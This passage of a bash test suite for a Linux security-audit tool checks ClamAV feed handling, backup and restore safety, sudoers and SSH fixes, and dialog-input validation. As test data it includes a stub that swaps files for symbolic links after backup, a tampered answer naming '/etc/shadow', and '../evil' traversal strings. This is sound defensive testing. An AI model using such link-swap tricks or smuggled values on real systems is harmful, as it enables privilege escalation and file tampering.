       && "${F_DETAIL[i]}${F_MANUAL[i]}" != *MalwarePatrol* && "${F_MANUAL[i]}" == *"YOUR-AUTH-KEY"*"YOUR-ID"* \
       && "${F_MANUAL[i]##*$'\n'}" == "sudo systemctl restart clamav-freshclam.service" && -z "$(bash -n <<< "${F_MANUAL[i]}" 2>&1)" \
       && "${CHECK_NOTE[check_deep_malware]:-}" != *"with your own key"* ]] && nosecret && echo "keyed-lists-none-is-a-finding"
    keyed_case "$UHK"
    [[ "$(fi_ "$K")" -eq 99 && "${CHECK_NOTE[check_deep_malware]:-}" == *"Extra virus signatures with your own key: URLhaus (urlhaus-api.abuse.ch); not set up: SecuriteInfo"* \
       && "${CHECK_NOTE[check_deep_malware]:-}" != *MalwarePatrol* ]] && nosecret && echo "keyed-lists-one-is-a-note"
    keyed_case "$SIK" "https://user:pw@URLhaus.abuse.ch/x/UHSECRET42/b.ndb" "$UHK" "$MPK"
    [[ "$(fi_ "$K")" -eq 99 && "${CHECK_NOTE[check_deep_malware]:-}" == *"Extra virus signatures with your own key: URLhaus (URLhaus.abuse.ch), SecuriteInfo (www.securiteinfo.com), MalwarePatrol (lists.malwarepatrol.net)"* \
       && "${CHECK_NOTE[check_deep_malware]:-}" != *"not set up"* ]] && nosecret && echo "keyed-lists-both-is-a-note"
    keyed_case "$MPK"; i=$(fi_ "$K")
    [[ $i -ne 99 && "${F_DETAIL[i]}" == *"- URLhaus (abuse.ch)"*"- SecuriteInfo"* && "${F_DETAIL[i]}${F_MANUAL[i]}" != *MalwarePatrol* \
       && "${CHECK_NOTE[check_deep_malware]:-}" == *"Extra virus signatures with your own key: MalwarePatrol (lists.malwarepatrol.net)"* ]] && nosecret && echo "keyed-lists-malwarepatrol-is-only-named"
    [[ "$(_clamav_keyed_feed "https://u:p@Lists.MalwarePatrol.net:443/cgi/getfile?receipt=1")" == MalwarePatrol && -z "$(_clamav_keyed_feed "https://abuse.ch.example/urlhaus.abuse.ch/x.ndb")" \
       && -z "$(_clamav_keyed_feed "https://notsecuriteinfo.com/x.hdb")" ]] && echo "keyed-lists-told-by-host"
) > "$W/clam.out" 2>&1
for t in clamui-without-clamav-offers-the-setup clamav-waiting-for-restart-is-not-offered-again no-clamav-is-an-optional-fix \
         clamtk-alone-scans-without-setup clamtk-scans-while-clamui-is-not-set-up clamscan-without-freshclam no-definitions-offers-download \
         old-definitions-found-and-scanned fresh-definitions-no-finding scan-as-account-on-one-file-system timeout-is-not-blamed-on-the-database \
         broken-definitions-offer-download unreadable-file-is-not-a-database-error infected-file-found database-directory-from-freshclam-conf \
         rollback-image-is-not-a-pending-restart only-the-missing-package-is-offered freshclam-waiting-for-restart freshclam-offered-despite-rollback \
         incomplete-definitions manual-steps-follow-the-service hit-from-a-stopped-scan failed-download-restarts-the-service \
         failed-download-still-turns-updates-on no-service-only-downloads malformed-status-hides-nothing runtime-mask-manual-steps \
         runtime-enable-made-permanent corrupted-cvd-is-a-database-error runtime-mask-fix-and-undo start-failure-keeps-the-download-status \
         start-failure-fails-the-fix runtime-enable-undo-restores-it unreadable-cvd-is-a-database-error broken-definitions-without-freshclam \
         old-definitions-without-freshclam scan-uses-the-database-directory layering-records-the-restart manual-steps-can-be-pasted \
         no-definitions-without-freshclam no-error-trap quoted-database-directory database-directory-checked failing-extra-source-found \
         later-success-clears-and-missing-is-a-note extra-sources-all-there definitions-fix-only-official-sets \
         extra-source-fix-comments-only-that-line extra-source-fix-undo passing-failure-is-a-note connection-failure-twice-is-a-finding \
         worked-before-is-a-note prefix-address-not-blamed only-later-sources-are-blocked labels-without-credentials-and-quotes \
         extra-source-fix-fails-when-nothing-matches refusal-once-is-a-note refusal-in-two-updates-is-a-finding file-there-means-it-worked \
         logtime-failure-counts logtime-success-clears official-line-clears-no-source no-promise-while-an-earlier-source-fails \
         definitions-fix-follows-exclusions restart-failure-keeps-the-change rate-limit-is-a-note not-a-database-in-two-updates \
         undo-restart-failure-keeps-the-restore rate-limit-stops-nothing unreadable-files-are-counted clean-scan-counts-files \
         counts-of-every-account-add-up clamscan-error-is-not-nothing-found one-file-error-is-counted-not-a-stop hit-and-a-stop \
         scan-counts-from-the-real-summary no-error-trap-on-scan-results no-summary-is-not-nothing-found empty-output-is-not-nothing-found \
         no-file-scanned-is-a-skip unlisted-hit-is-a-finding unlisted-hit-not-expectable engine-error-shown-at-exit-0 hit-without-summary-noted \
         stop-at-exit-0-is-not-nothing-found error-after-summary-is-not-a-stop stop-of-one-account-named \
         file-engine-error-is-not-broken-definitions message-of-second-account-quoted \
         clamui-offers-clamd missing-helper-is-offered pending-helper-not-offered helper-needs-clamui-version \
         helper-mismatch-offers-update matching-helper-is-fine clamd-not-set-up-found clamd-no-fix-without-definitions \
         clamd-running-notify-offered clamd-all-set clamd-group-offered clamd-other-group-only-a-note clamd-stopped-only-started \
         clamd-fix-waits-for-definitions clamd-fix-one-socket-line-and-notify clamd-fix-undo clamd-fix-twice-changes-nothing \
         notify-after-a-last-line-without-break clamd-fix-turns-on-its-own-socket-line helper-good-signature-layered helper-never-applied-live \
         helper-update-replaces-the-old helper-undo-only-when-layered helper-undo-skips-the-rollback-image helper-copy-kept helper-older-copies-deleted helper-undo-puts-the-old-back helper-undo-changed-copy-not-used helper-undo-checks-the-copy-checksum helper-undo-without-copy-said helper-no-copy-nothing-layered helper-wrong-key-refused helper-other-signer-refused \
         shipped-key-is-the-pinned-one helper-changed-file-refused helper-checksum-refused helper-other-package-refused \
         helper-failed-download-refused extra-sigs-off-by-default extra-sigs-on-offered extra-sigs-block-added \
         extra-sigs-added-once extra-sigs-on-and-set-up custom-check-reads-the-block extra-sigs-off-offered \
         extra-sigs-block-taken-out extra-sigs-taken-out-once extra-sigs-off-undo extra-sigs-on-undo \
         extra-sigs-damaged-block-left-alone keyed-lists-setting-off-is-a-note keyed-lists-none-is-a-finding keyed-lists-one-is-a-note keyed-lists-both-is-a-note keyed-lists-malwarepatrol-is-only-named keyed-lists-told-by-host helper-offered-without-clamav \
         clamui-version-from-the-system-only helper-never-goes-backwards antivirus-boolean-only-a-note group-undo-only-when-a-member clamd-group-member-other-cause group-undo-never-removes-a-membership-it-did-not-add clamd-group-args-checked clamd-group-dotted-name-and-odd-name-manual clamd-group-etc-group-written-safely clamd-group-etc-group-copy-run clamd-socket-plain-paths-only \
         helper-asset-name-strict helper-expired-key-refused helper-expired-signature-refused helper-subkey-signature-accepted dnf-clamd-alone-manual \
         clamd-running-not-enabled-offered clamd-runtime-only-not-set-up clamd-fix-needs-the-socket clamd-undo-line-level \
         helper-not-offered-with-a-bad-key helper-wrong-key-refused-before-download helper-expired-key-said-before-download helper-key-problem-told-at-check-time \
         extra-sigs-drift-found extra-sigs-drift-block-rewritten extra-sigs-drift-undo extra-sigs-ignore-list-is-drift extra-sigs-ignore-list-taken-out extra-sigs-ignore-list-undo-said extra-sigs-off-reloads-clamd extra-sigs-off-no-reload-when-clamd-stopped \
         database-directory-every-folder-above clamd-definitions-links-not-counted clamd-undo-refuses-a-link clamd-undo-goes-on-after-a-refused-file helper-manual-checks-the-key \
         helper-undo-uninstall-quoted helper-copy-name-matched-exactly extra-sigs-off-no-rm-in-open-folder \
         extra-sigs-kept-files-said-fix-kept helper-manual-as-strict-as-the-fix; do
    expect "$W/clam.out" "$t" "$t"
done

# ---------------------------------------------------------------- 6. safety details
echo "== 6. safety details"
printf 'root-owned\n' > "$W/rootfile"; chmod 644 "$W/rootfile"
printf 'secret\n' > "$W/rootsecret"; chmod 600 "$W/rootsecret"
(
    # shellcheck source=../bazzite-sec-audit.sh
    source "$TOOL"
    _load_check_table
    detect_desktop_user
    RUN_ID="t6"; RUN_LOG="$W/t6.log"; STATE_DIR="$STATE"; CURRENT_FINDING=0
    # fwr_fake VERDICT [WAY] — a stand-in for lib/fwreach.py (in the
    # subshell that calls it): every socket gets VERDICT and, unless it is
    # closed, the way in WAY (the fields of a W record after its ID: kind,
    # name, interface, family, sources, what; by default the default zone's
    # range 1025-65535/tcp, from any address). FWR_FAKE_K, when set, is a K
    # record (rule) for every socket. The zone is the smoke firewall's
    # (as $W/fw-state0.json has it).
    fwr_fake() {
        FWR_FAKE_V="$1"; FWR_FAKE_W="${2:-$'zone\tFedoraWorkstation\teth0\tipv4\tany\tport range 1025-65535/tcp'}"
        _fwr_run() {
            local it
            printf 'S\tengine\tnft\t\nS\tfirewalld\trunning\t2.5.2\tnftables\tFedoraWorkstation\n'
            printf 'Z\tFedoraWorkstation\tdefault,active\tdefault\tenp5s0\t\t0\t1025-65535/udp 1025-65535/tcp\t\tdhcpv6-client samba-client ssh\t1025-65535/udp 1025-65535/tcp 25565/tcp 47990/tcp 47984/tcp\t\n'
            for it in ${1//,/ }; do
                printf 'L\t%s\t%s\t0\n' "${it%%:*}" "$FWR_FAKE_V"
                [[ "$FWR_FAKE_V" == closed ]] || printf 'W\t%s\t%s\n' "${it%%:*}" "$FWR_FAKE_W"
                [[ -z "${FWR_FAKE_K:-}" ]] || printf 'K\t%s\t%s\n' "${it%%:*}" "${FWR_FAKE_K//PORT/${it##*:}}"
            done
            printf '%s' "${FWR_FAKE_EXTRA:-}"
        }
        _fwr_gate() { printf 'ok\t%s\n' "$1"; }
        _fwr_reset
    }
    # fwr_zones RECORD... — a stand-in for lib/fwreach.py (in the subshell
    # that calls it) that reports these zones: each RECORD is a Z record's
    # fields joined by "|" (zone|flags|target|interfaces|sources|single|
    # wide|wide-rich|services|ports|protocols), "E|zone|entry|state|why" or
    # "U|zone:NAME|kind|table|chain|handle|rule";
    # FWR_FAKE_DEF is the default zone. gate narrow says ok.
    fwr_zones() {
        FWR_FAKE_Z=("$@")
        _fwr_run() {
            local z
            printf 'S\tengine\tnft\t\nS\tfirewalld\trunning\t2.5.2\tnftables\t%s\n' "${FWR_FAKE_DEF:-FedoraWorkstation}"
            for z in "${FWR_FAKE_Z[@]}"; do
                if [[ "$z" == [EU]\|* ]]; then printf '%s\n' "${z//|/$'\t'}"; else printf 'Z\t%s\n' "${z//|/$'\t'}"; fi
            done
        }
        _fwr_gate_narrow() { printf 'ok\tnarrow\n'; }
        _fwr_reset
    }
    cp "$W/fw-state0.json" "$W/fw-state.json"

    # Files in a home folder are backed up and restored as their owner.
    f="$UH/t6.conf"
    runuser -u "$U" -- sh -c 'printf "orig\n" > "$1"' sh "$f"
    bash -e -c "$(_backup_cmd "$f" "$U")" && echo "backup-ok"
    runuser -u "$U" -- sh -c 'printf "changed\n" > "$1"' sh "$f"
    bash -e -c "$(_restore_cmd "$f" "$U")" && [[ "$(cat "$f")" == orig ]] && echo "restore-ok"
    runuser -u "$U" -- ln -sfn "$W/rootfile" "$f"
    bash -c "$(_restore_cmd "$f" "$U")" 2>/dev/null
    [[ "$(cat "$W/rootfile")" == root-owned ]] && echo "symlink-restore-blocked"
    CURRENT_FINDING=1
    runuser -u "$U" -- ln -sfn "$W/rootsecret" "$f"
    bash -e -c "$(_backup_cmd "$f" "$U")" 2>/dev/null || echo "symlink-backup-refused"
    grep -rqs secret "$STATE/backups/t6/f1" || echo "secret-not-copied"
    rm -f "$f"
    # A backup that cannot be read stops the fix; a rollback then keeps the file.
    CURRENT_FINDING=5
    runuser -u "$U" -- sh -c 'printf data > "$1"; chmod 200 "$1"' sh "$f"
    bash -e -c "$(_backup_cmd "$f" "$U")" 2>/dev/null || true
    bash -c "$(_restore_cmd "$f" "$U")" 2>/dev/null
    [[ "$(stat -c %s "$f")" == 4 ]] && echo "failed-backup-no-truncate"
    rm -f "$f"
    # Root's own files: a symbolic link in the file's place stops the
    # backup (nothing copied) and the undo (nothing written through it);
    # a plain file is backed up and put back.
    (
        CURRENT_FINDING=6; RD="$RW/t6-root"; mkdir -p "$RD"
        printf 'secret\n' > "$W/t6-target"; ln -sfn "$W/t6-target" "$RD/zone.xml"
        ! bash -e -c "$(_backup_cmd "$RD/zone.xml")" 2> "$W/t6-bk.err" && grep -q 'is a symbolic link: not changed' "$W/t6-bk.err" \
            && ! grep -rqs secret "$STATE/backups/t6/f6" && ok1=1
        rm -f "$RD/zone.xml"; printf 'orig\n' > "$RD/zone.xml"; chmod 640 "$RD/zone.xml"
        bash -e -c "$(_backup_cmd "$RD/zone.xml")" && printf 'new\n' > "$RD/zone.xml"
        mv "$RD/zone.xml" "$RD/zone.new"; ln -sfn "$W/t6-target" "$RD/zone.xml"
        ! bash -c "${_UNDO_TRAP}"$'\n'"$(_restore_cmd "$RD/zone.xml")" 2> "$W/t6-rs.err" && grep -q 'symbolic link: not restored' "$W/t6-rs.err" \
            && [[ "$(cat "$W/t6-target")" == secret ]] && ok2=1
        rm -f "$RD/zone.xml"; mv "$RD/zone.new" "$RD/zone.xml"
        bash -e -c "$(_restore_cmd "$RD/zone.xml")" && [[ "$(cat "$RD/zone.xml")" == orig && "$(stat -c %a "$RD/zone.xml")" == 640 && ! -L "$RD/zone.xml" ]] \
            && [[ "${ok1:-}" == 1 && "${ok2:-}" == 1 ]] && echo "root-backup-restore-refuse-symlink"
        # A folder another account can change (group or others may write
        # it, or it is a link): no backup there, and the undo does not
        # write there either; a refused restore lets the rest of the undo
        # run (a reload after it) and the step fails at its end.
        GD="$RW/t6-open"; rm -rf "$GD"; mkdir -p "$GD"; printf 'orig\n' > "$GD/a.conf"
        bash -e -c "$(_backup_cmd "$GD/a.conf")" && printf 'new\n' > "$GD/a.conf" && chmod 775 "$GD"
        ! bash -e -c "$(_backup_cmd "$GD/a.conf")" 2> "$W/t6-gw.err" && grep -q 'can be changed by another account' "$W/t6-gw.err" && ok3=1
        rm -f "$W/t6-after"
        ! bash -c "${_UNDO_TRAP}"$'\n'"$(_restore_cmd "$GD/a.conf")"$'\n'": > $(printf %q "$W/t6-after")" 2> "$W/t6-gw.err" \
            && grep -q 'not restored' "$W/t6-gw.err" && [[ -e "$W/t6-after" && "$(cat "$GD/a.conf")" == new ]] && ok4=1
        chmod 755 "$GD"; ln -sfn "$GD" "$RW/t6-link"
        ! bash -e -c "$(_backup_cmd "$RW/t6-link/a.conf")" 2> /dev/null && ok5=1
        # The step's own status still counts without a refusal; with
        # everything in order the file is put back.
        ! bash -c "${_UNDO_TRAP}"$'\n'"false" && bash -c "${_UNDO_TRAP}"$'\n'"$(_restore_cmd "$GD/a.conf")" \
            && [[ "$(cat "$GD/a.conf")" == orig && "${ok3:-}${ok4:-}${ok5:-}" == 111 ]] && echo "root-backup-restore-refuse-open-folder"
        # Every folder up to / counts, not only the file's own: a folder of
        # root's (0755) below one others may write (0777, or a sticky 1777
        # like /tmp) is refused too, for the backup and for the undo.
        for pm in 777 1777; do
            OP="$RW/t6-up$pm"; rm -rf "$OP"; mkdir -p "$OP/conf"; chmod 755 "$OP/conf"; printf 'orig\n' > "$OP/conf/a.conf"
            bash -e -c "$(_backup_cmd "$OP/conf/a.conf")" && printf 'new\n' > "$OP/conf/a.conf" && chmod "$pm" "$OP" || continue
            ! bash -e -c "$(_backup_cmd "$OP/conf/a.conf")" 2> "$W/t6-up.err" && grep -q 'can be changed by another account' "$W/t6-up.err" \
                && ! bash -c "${_UNDO_TRAP}"$'\n'"$(_restore_cmd "$OP/conf/a.conf")" 2> /dev/null && [[ "$(cat "$OP/conf/a.conf")" == new ]] \
                && ! bash -c "$(_root_dir_check "$OP/conf")" && bash -c "$(_root_dir_check "$RW")" && ok6+="1"
        done
        [[ "${ok6:-}" == 11 ]] && echo "root-backup-every-folder-above"
        # The undo of a file of an account's own (OWNER) fails when the
        # write or the delete as that account fails.
        OF="$RW/t6-own"; rm -rf "$OF"; mkdir -p "$OF"; printf 'orig\n' > "$OF/u.conf"; chown "$U" "$OF/u.conf"
        CURRENT_FINDING=7; bash -e -c "$(_backup_cmd "$OF/u.conf" "$U")"
        chmod 555 "$OF"; chown root "$OF/u.conf"; chmod 644 "$OF/u.conf"
        ! bash -c "${_UNDO_TRAP}"$'\n'"$(_restore_cmd "$OF/u.conf" "$U")" 2> /dev/null && ok7=1
        rm -f "$(_bk_path "$OF/u.conf")"; : > "$(_bk_path "$OF/u.conf").absent"
        ! bash -c "${_UNDO_TRAP}"$'\n'"$(_restore_cmd "$OF/u.conf" "$U")" 2> /dev/null && [[ -e "$OF/u.conf" && "${ok7:-}" == 1 ]] \
            && echo "owner-restore-failure-fails-the-undo"
        chmod 755 "$OF"
        # The undo of a root file the fix created deletes it again; a delete
        # that fails (here a folder in its place) fails the undo too.
        AD="$RW/t6-absent"; rm -rf "$AD"; mkdir -p "$AD"; chmod 755 "$AD"
        CURRENT_FINDING=8; bash -e -c "$(_backup_cmd "$AD/new.conf")" && printf 'x\n' > "$AD/new.conf"
        bash -c "${_UNDO_TRAP}"$'\n'"$(_restore_cmd "$AD/new.conf")" && [[ ! -e "$AD/new.conf" ]] && ok8=1
        mkdir "$AD/new.conf"
        ! bash -c "${_UNDO_TRAP}"$'\n'"$(_restore_cmd "$AD/new.conf")" 2> /dev/null && [[ -d "$AD/new.conf" && "${ok8:-}" == 1 ]] \
            && echo "root-undo-delete-failure-fails-the-undo"
        # Root's own files are edited in a copy beside them and swapped in
        # (_root_replace): their mode is kept, a new file is readable by
        # all, no copy is left behind, and nothing is written in place.
        IP="$RW/t6-inplace"; rm -rf "$IP"; mkdir -p "$IP/sddm.d"; chmod 755 "$IP" "$IP/sddm.d"
        printf '[Autologin]\nUser=kid\nSession=plasma\n' > "$IP/kde.conf"; chmod 640 "$IP/kde.conf"
        printf '[main]\nenabled=1\n[copr:x]\ngpgcheck=0\n' > "$IP/c.repo"; chmod 600 "$IP/c.repo"
        apply_change() { printf '%s\n' "$1" > "$W/t6-ip.sh"; return 0; }
        CURRENT_FINDING=9; fix_autologin_off "$IP/kde.conf"; bash "$W/t6-ip.sh" > /dev/null 2>&1; r1=$?
        ! grep -q 'sed -i' "$W/t6-ip.sh" && ip0=1
        CURRENT_FINDING=10; fix_repo_setting "$IP/c.repo" "copr:x" gpgcheck 1; bash "$W/t6-ip.sh" > /dev/null 2>&1; r2=$?
        ! grep -q 'sed -i' "$W/t6-ip.sh" && ip0+="1"
        CURRENT_FINDING=11; fix_autologin_override; sed -i "s|/etc/sddm.conf.d|$IP/sddm.d|g" "$W/t6-ip.sh"; bash "$W/t6-ip.sh" > /dev/null 2>&1; r3=$?
        [[ $r1 -eq 0 && $r2 -eq 0 && $r3 -eq 0 && "${ip0:-}" == 11 && "$(sed -n 2p "$IP/kde.conf")" == "# disabled by bazzite-sec-audit: User=kid" \
           && "$(stat -c %a "$IP/kde.conf")" == 640 && "$(sed -n 4p "$IP/c.repo")" == "gpgcheck=1" && "$(stat -c %a "$IP/c.repo")" == 600 \
           && "$(cat "$IP/sddm.d/zz-bazzite-sec-audit.conf")" == $'[Autologin]\nUser=' && "$(stat -c %a "$IP/sddm.d/zz-bazzite-sec-audit.conf")" == 644 ]] \
            && ! compgen -G "$IP/*.??????" > /dev/null && ! compgen -G "$IP/sddm.d/*.??????" > /dev/null && ip1=1
        # A link put in the file's place is refused: nothing written through it.
        printf 'User=x\n' > "$W/t6-ip-target"; rm -f "$IP/kde.conf"; ln -s "$W/t6-ip-target" "$IP/kde.conf"
        CURRENT_FINDING=12; fix_autologin_off "$IP/kde.conf"
        ! bash "$W/t6-ip.sh" > /dev/null 2>&1 && [[ "$(cat "$W/t6-ip-target")" == "User=x" && -L "$IP/kde.conf" && "${ip1:-}" == 1 ]] \
            && echo "root-files-edited-beside-and-swapped"
        unset -f apply_change
    )

    # Findings are matched across runs without their counts, but with names.
    [[ "$(_delta_key c "The system image is 40 days old")" == "$(_delta_key c "The system image is 41 days old")" ]] \
        && [[ "$(_delta_key c "Account 'kid1' has no password")" != "$(_delta_key c "Account 'kid2' has no password")" ]] \
        && echo "delta-key-ok"

    # A report folder the desktop user cannot write is refused.
    ! _report_dir_usable "$W/rootdir-t6" 2>/dev/null && _report_dir_usable "$UH/Documents/t6ok" && echo "report-dir-checked"

    # The weekly timer's copy is compared with the running tool.
    _timer_installed() { return 0; }
    mkdir -p "$W/inst"; cp -R "$HERE/../lib" "$HERE/../checks" "$HERE/../ui" "$HERE/../release-signers" "$TOOL" "$W/inst/"
    ! installed_copy_outdated "$W/inst" && echo x >> "$W/inst/lib/ui.sh" && installed_copy_outdated "$W/inst" && echo "timer-copy-compared"

    # The sudo fix keeps the rule and only brings the password back.
    printf 'root ALL=(ALL) ALL\nbdatest ALL=(ALL) NOPASSWD: ALL\n' > "$RW/sudoers-t6"
    apply_change() { bash -c "set -euo pipefail
$1"; }
    CURRENT_FINDING=2
    fix_sudo_line "$RW/sudoers-t6" 2 "bdatest ALL=(ALL) NOPASSWD: ALL"
    grep -qx 'bdatest ALL=(ALL) PASSWD: ALL' "$RW/sudoers-t6" && echo "sudo-rule-kept"
    # The edited rules are written beside the file and put in its place:
    # never through a link swapped in after the backup (the file it points
    # to stays as it is: the mv stub swaps it once the backup is made), nor
    # in a folder another account can change.
    mkdir -p "$W/swap-bin"
    printf '#!/bin/bash\n/usr/bin/mv "$@" || exit\nif [ -n "${SWAP:-}" ] && [ ! -e "$SWAP_FLAG" ]; then : > "$SWAP_FLAG"; /usr/bin/mv -- "$SWAP" "$SWAP.moved"; ln -s -- "$SWAP_TO" "$SWAP"; fi\n' > "$W/swap-bin/mv"
    chmod 755 "$W/swap-bin/mv"
    (
        printf 'root ALL=(ALL) ALL\nbdatest ALL=(ALL) NOPASSWD: ALL\n' > "$RW/sudoers-sw"; cp "$RW/sudoers-sw" "$RW/sudoers-target"; cp "$RW/sudoers-sw" "$W/sudoers-sw.orig"
        mkdir -p "$W/vs-ok"; printf '#!/bin/bash\nexit 0\n' > "$W/vs-ok/visudo"; chmod 755 "$W/vs-ok/visudo"
        apply_change() { PATH="$W/swap-bin:$W/vs-ok:$PATH" bash -c "set -euo pipefail
$1"; }
        CURRENT_FINDING=9; rm -f "$W/swap.flag"
        export SWAP="$RW/sudoers-sw" SWAP_TO="$RW/sudoers-target" SWAP_FLAG="$W/swap.flag"
        fix_sudo_line "$RW/sudoers-sw" 2 "bdatest ALL=(ALL) NOPASSWD: ALL" 2> "$W/sl.err"; r1=$?
        unset SWAP SWAP_TO SWAP_FLAG
        cp "$W/sudoers-sw.orig" "$W/sudoers-open"; chmod 644 "$W/sudoers-open"
        fix_sudo_line "$W/sudoers-open" 2 "bdatest ALL=(ALL) NOPASSWD: ALL" 2> "$W/so.err"; r2=$?
        [[ $r1 -ne 0 && $r2 -ne 0 && -e "$W/swap.flag" && -L "$RW/sudoers-sw" ]] && cmp -s "$RW/sudoers-target" "$W/sudoers-sw.orig" \
            && cmp -s "$RW/sudoers-sw.moved" "$W/sudoers-sw.orig" && cmp -s "$W/sudoers-open" "$W/sudoers-sw.orig" \
            && grep -q "not changed: $RW/sudoers-sw (it is a link)" "$W/sl.err" && grep -q "can be changed by another account" "$W/so.err" \
            && [[ -z "$(find "$RW" "$W" -maxdepth 1 -name 'sudoers-*.??????')" ]] && echo "sudo-fix-refuses-link-and-open-folder"
        rm -f "$RW/sudoers-sw" "$RW/sudoers-sw.moved" "$RW/sudoers-target"
    )
    # A rollback inside a fix says "restored" only when the file was put
    # back: here visudo fails, once plainly, once after the file was
    # swapped for a link (the restore refuses it).
    (
        mkdir -p "$W/vs-bin"; printf 'root ALL=(ALL) ALL\nbdatest ALL=(ALL) NOPASSWD: ALL\n' > "$RW/sudoers-rb"; cp "$RW/sudoers-rb" "$W/sudoers-rb.orig"
        printf '#!/bin/bash\nif [ -n "${SWAP:-}" ]; then mv -- "$SWAP" "$SWAP.moved"; ln -s /dev/null "$SWAP"; fi\nexit 1\n' > "$W/vs-bin/visudo"; chmod 755 "$W/vs-bin/visudo"
        apply_change() { PATH="$W/vs-bin:$PATH" bash -c "set -euo pipefail
$1"; }
        CURRENT_FINDING=8
        fix_sudo_line "$RW/sudoers-rb" 2 "bdatest ALL=(ALL) NOPASSWD: ALL" 2> "$W/rb1.err"; r1=$?
        cmp -s "$RW/sudoers-rb" "$W/sudoers-rb.orig" && [[ $r1 -ne 0 ]] && grep -qx 'visudo rejected the change; restored' "$W/rb1.err" && ok1=1
        export SWAP="$RW/sudoers-rb"; fix_sudo_line "$RW/sudoers-rb" 2 "bdatest ALL=(ALL) NOPASSWD: ALL" 2> "$W/rb2.err"; r2=$?; unset SWAP
        [[ $r2 -ne 0 && -L "$RW/sudoers-rb" && "${ok1:-}" == 1 ]] && grep -q 'visudo rejected the change; NOT restored' "$W/rb2.err" \
            && ! grep -q '; restored' "$W/rb2.err" && echo "rollback-says-not-restored"
        rm -f "$RW/sudoers-rb" "$RW/sudoers-rb.moved"
    )

    # The SSH fix fails (and restores) when another file wins over its drop-in.
    apply_change() { printf '%s\n' "$1" > "$W/ssh-fix.sh"; }
    CURRENT_FINDING=3
    fix_ssh_dropin "PasswordAuthentication no"
    # Point the drop-in (not its backup copy) at a scratch file (where only
    # root can change the folders: the fix writes nowhere else).
    sed -i -E "s#(^|[ '])${_SSH_DROPIN}#\\1$RW/sshd-dropin.conf#g" "$W/ssh-fix.sh"
    bash -c "set -euo pipefail
$(cat "$W/ssh-fix.sh")" 2> "$W/ssh-fix.err" || echo "ssh-not-effective-refused"
    grep -q 'sets PasswordAuthentication first' "$W/ssh-fix.err" && [[ ! -e "$RW/sshd-dropin.conf" ]] && echo "ssh-restored"
    # ... and says so plainly when sshd -T itself fails.
    mkdir -p "$W/bin-nosshd"
    printf '#!/bin/bash\n[[ "$1" == "-T" ]] && exit 1\nexit 0\n' > "$W/bin-nosshd/sshd"; chmod 755 "$W/bin-nosshd/sshd"
    PATH="$W/bin-nosshd:$PATH" bash -c "set -euo pipefail
$(cat "$W/ssh-fix.sh")" 2> "$W/ssh-fix.err" || true
    grep -q 'could not read the effective SSH configuration' "$W/ssh-fix.err" && echo "ssh-T-failure-named"
    CURRENT_FINDING=4
    fix_ssh_dropin "PermitEmptyPasswords no"
    # Point the drop-in (not its backup copy) at a scratch file.
    cp "$W/ssh-fix.sh" "$W/ssh-fix.orig"
    sed -i -E "s#(^|[ '])${_SSH_DROPIN}#\\1$RW/sshd-dropin.conf#g" "$W/ssh-fix.sh"
    bash -c "set -euo pipefail
$(cat "$W/ssh-fix.sh")" 2>/dev/null && grep -qx 'PermitEmptyPasswords no' "$RW/sshd-dropin.conf" && echo "ssh-effective-applied"
    # The drop-in swapped for a link after its backup (the mv stub above):
    # refused, the file it points to stays as it is (and no copy is left
    # beside it).
    printf 'keep me\n' > "$RW/sshd-target"; rm -f "$W/swap.flag"
    sed -E "s#(^|[ '])${_SSH_DROPIN}#\\1$RW/sshd-dropin.conf#g" "$W/ssh-fix.orig" > "$W/ssh-fix.sh"
    SWAP="$RW/sshd-dropin.conf" SWAP_TO="$RW/sshd-target" SWAP_FLAG="$W/swap.flag" PATH="$W/swap-bin:$PATH" bash -c "set -euo pipefail
$(cat "$W/ssh-fix.sh")" 2> "$W/ssh-link.err"; rc=$?
    [[ $rc -ne 0 && -e "$W/swap.flag" && -L "$RW/sshd-dropin.conf" && "$(cat "$RW/sshd-target")" == "keep me" \
       && -z "$(find "$RW" -maxdepth 1 -name 'sshd-dropin.conf.??????')" ]] \
        && grep -q "not changed: $RW/sshd-dropin.conf (it is a link)" "$W/ssh-link.err" && echo "ssh-dropin-link-refused"
    rm -f "$RW/sshd-dropin.conf" "$RW/sshd-dropin.conf.moved" "$RW/sshd-target"

    # A crashed kdialog inside $(...) still moves the UI off KDE.
    _as_desktop_user() { return 3; }
    UI_MODE=kde
    ui_checklist "pick" a "A" on b "B" off > "$W/cl.out" < /dev/null
    [[ "$UI_MODE" == none && "$(cat "$W/cl.out")" == a ]] && echo "kdialog-fallback-ok"
    # ... and later dialogs, even in $(...), do not start it again.
    RUN_TMP="$W/rt"; mkdir -p "$RUN_TMP"
    _as_desktop_user() { echo x >> "$W/kd-calls"; return 3; }
    UI_MODE=kde
    out=$(ui_checklist "pick" a "A" on b "B" off < /dev/null)
    UI_MODE=kde
    out=$(ui_radiolist "pick" a "A" on b "B" off < /dev/null)
    [[ "$(wc -l < "$W/kd-calls")" -eq 1 ]] && echo "kdialog-not-retried"
    RUN_TMP=""

    # A dialog's answer only counts when it was offered. Here a tampered
    # answer to the SUID fix's list names a file it never listed, which
    # would end up in the stored undo step.
    UI_MODE=kde
    _as_desktop_user() { printf '4777|/etc/shadow\n'; }
    apply_change() { printf '%s\n%s\n' "$1" "$2" > "$W/suid-fix.txt"; return 1; }
    fix_strip_suid "4755|/opt/game/helper"
    grep -q '/opt/game/helper' "$W/suid-fix.txt" && ! grep -q shadow "$W/suid-fix.txt" && echo "checklist-unoffered-dropped"
    _as_desktop_user() { echo "check:../evil"; }
    ! ui_menu "m" "Open" "Finish" "check:check_sudo" "row" > /dev/null && echo "menu-unoffered-dropped"
    _as_desktop_user() { echo "../evil"; }
    ! ui_radiolist "r" "20000101-000000" "a run" on > /dev/null && echo "radiolist-unoffered-dropped"
    unset -f apply_change
    _as_desktop_user() { echo x >> "$W/kd-calls"; return 3; }

    # SSH: accounts without a key are named; failed logins are counted by program.
    _users_with_keys() { echo "$U"; }
    REGULAR_USERS=("$U" nokeyuser); USE_SSH=1; CURRENT_CHECK=check_ssh_server
    : > "$W/calls.log"
    check_ssh_server
    grep -q 'over SSH after this fix): nokeyuser.' < <(printf '%s\n' "${F_DETAIL[@]}") && echo "nokey-listed"
    grep -q 'journalctl -t sshd -t sshd-session' "$W/calls.log" && echo "ssh-log-by-program"

    # mDNS answers on 5353/udp are expected from any program.
    _listener_known chrome 5353 udp > /dev/null && ! _listener_known chrome 5353 tcp > /dev/null && echo "mdns-known"

    # Before pkexec asks for the password, the person is told why, in an
    # information dialog: "don't show again" can never remember a Cancel.
    # Without a desktop the explanation is skipped, not fatal.
